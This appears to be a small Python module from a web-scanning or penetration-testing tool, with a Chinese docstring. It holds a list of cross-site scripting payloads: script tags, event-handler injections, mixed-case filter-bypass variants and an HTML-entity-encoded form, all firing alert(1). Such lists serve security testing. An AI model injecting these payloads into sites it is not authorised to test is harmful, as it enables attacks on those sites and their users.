"""
存放XSS Payloads
"""

HTML_PAYLOADS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(1)>",
    "'-alert(1)-'",
    "\"-alert(1)-\"",
    "<a href=javascript:alert(1)>click</a>",
    # 新增大小写绕过
    "<ScRiPt>alert(1)</ScRiPt>",
    "<img SrC=x OnErRoR=alert(1)>",
    # 新增短payload
    "<svg/onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;",  # HTML实体编码
]
